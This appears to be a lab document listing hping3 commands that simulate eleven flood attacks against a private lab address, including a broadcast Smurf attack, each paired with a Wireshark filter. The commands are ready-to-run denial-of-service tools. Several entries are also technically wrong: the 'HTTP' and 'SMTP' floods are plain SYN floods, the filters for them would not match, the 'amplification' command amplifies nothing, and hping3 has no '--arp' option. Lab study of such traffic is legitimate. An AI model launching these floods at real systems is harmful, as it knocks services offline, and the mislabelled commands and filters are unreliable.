# Commands Used

This section contains the commands used to simulate various flood
attacks in the laboratory environment using **hping3**, along with the
corresponding **Wireshark display filters** used to analyze the
generated network traffic.

------------------------------------------------------------------------

# 1. SYN Flood Attack

### Command

``` bash
sudo hping3 -S --flood -p 80 192.168.56.102
```

**Explanation**

-   `sudo` -- Executes the command with administrator privileges.
-   `hping3` -- Packet crafting and network testing tool.
-   `-S` -- Sets the TCP SYN flag.
-   `--flood` -- Sends packets continuously at the maximum possible
    rate.
-   `-p 80` -- Targets port 80 (HTTP service).
-   `192.168.56.102` -- Target machine's IP address.

### Wireshark Display Filter

``` text
tcp.flags.syn==1 && tcp.flags.ack==0
```

------------------------------------------------------------------------

# 2. UDP Flood Attack

### Command

``` bash
sudo hping3 --udp --flood -p 80 192.168.56.102
```

**Explanation**

-   `sudo` -- Runs with administrator privileges.
-   `hping3` -- Packet generation tool.
-   `--udp` -- Sends UDP packets.
-   `--flood` -- Sends packets continuously.
-   `-p 80` -- Targets port 80.
-   `192.168.56.102` -- Target IP address.

### Wireshark Display Filter

``` text
udp
```

------------------------------------------------------------------------

# 3. ICMP Flood Attack

### Command

``` bash
sudo hping3 --icmp --flood 192.168.56.102
```

**Explanation**

-   `sudo` -- Administrator privileges.
-   `hping3` -- Packet crafting tool.
-   `--icmp` -- Sends ICMP Echo Request packets.
-   `--flood` -- Continuously sends packets.
-   `192.168.56.102` -- Target IP address.

### Wireshark Display Filter

``` text
icmp
```

------------------------------------------------------------------------

# 4. HTTP Flood Attack

### Command

``` bash
sudo hping3 -S -p 80 --flood 192.168.56.102
```

**Explanation**

-   `sudo` -- Administrator privileges.
-   `hping3` -- Packet generation tool.
-   `-S` -- Sends TCP SYN packets.
-   `-p 80` -- Targets HTTP port 80.
-   `--flood` -- High-speed continuous packet transmission.
-   `192.168.56.102` -- Target IP address.

### Wireshark Display Filter

``` text
http.request
```

------------------------------------------------------------------------

# 5. DNS Flood Attack

### Command

``` bash
sudo hping3 --udp -p 53 --flood 192.168.56.102
```

**Explanation**

-   `sudo` -- Administrator privileges.
-   `hping3` -- Packet crafting tool.
-   `--udp` -- Sends UDP packets.
-   `-p 53` -- Targets DNS service.
-   `--flood` -- Sends packets continuously.
-   `192.168.56.102` -- Target IP address.

### Wireshark Display Filter

``` text
dns
```

------------------------------------------------------------------------

# 6. SMTP Flood Attack

### Command

``` bash
sudo hping3 -S -p 25 --flood 192.168.56.102
```

**Explanation**

-   `sudo` -- Administrator privileges.
-   `hping3` -- Packet crafting tool.
-   `-S` -- Sends TCP SYN packets.
-   `-p 25` -- Targets SMTP service.
-   `--flood` -- Sends packets continuously.
-   `192.168.56.102` -- Target IP address.

### Wireshark Display Filter

``` text
smtp
```

------------------------------------------------------------------------

# 7. ARP Flood Attack

### Command

``` bash
sudo hping3 --arp --flood 192.168.56.102
```

**Explanation**

-   `sudo` -- Administrator privileges.
-   `hping3` -- Packet generation tool.
-   `--arp` -- Sends ARP packets.
-   `--flood` -- Sends packets continuously.
-   `192.168.56.102` -- Target IP address.

### Wireshark Display Filter

``` text
arp
```

------------------------------------------------------------------------

# 8. DNS Amplification Attack (Simulated)

### Command

``` bash
sudo hping3 --udp -p 53 --flood 192.168.56.102
```

**Explanation**

-   `sudo` -- Administrator privileges.
-   `hping3` -- Packet crafting tool.
-   `--udp` -- Sends UDP packets.
-   `-p 53` -- Targets DNS service.
-   `--flood` -- Sends packets continuously.
-   `192.168.56.102` -- Target IP address.

### Wireshark Display Filter

``` text
dns && udp.length > 512
```

------------------------------------------------------------------------

# 9. NTP Flood Attack

### Command

``` bash
sudo hping3 --udp -p 123 --flood 192.168.56.102
```

**Explanation**

-   `sudo` -- Administrator privileges.
-   `hping3` -- Packet generation tool.
-   `--udp` -- Sends UDP packets.
-   `-p 123` -- Targets NTP service.
-   `--flood` -- Sends packets continuously.
-   `192.168.56.102` -- Target IP address.

### Wireshark Display Filter

``` text
ntp
```

------------------------------------------------------------------------

# 10. SIP Flood Attack

### Command

``` bash
sudo hping3 -S -p 5060 --flood 192.168.56.102
```

**Explanation**

-   `sudo` -- Administrator privileges.
-   `hping3` -- Packet generation tool.
-   `-S` -- Sends TCP SYN packets.
-   `-p 5060` -- Targets SIP service.
-   `--flood` -- Sends packets continuously.
-   `192.168.56.102` -- Target IP address.

### Wireshark Display Filter

``` text
sip
```

------------------------------------------------------------------------

# 11. SMURF Attack (Simulated)

### Command

``` bash
sudo hping3 --icmp --flood 192.168.56.255
```

**Explanation**

-   `sudo` -- Administrator privileges.
-   `hping3` -- Packet generation tool.
-   `--icmp` -- Sends ICMP packets.
-   `--flood` -- Sends packets continuously.
-   `192.168.56.255` -- Broadcast address used for the simulation.

### Wireshark Display Filter

``` text
icmp
```

------------------------------------------------------------------------
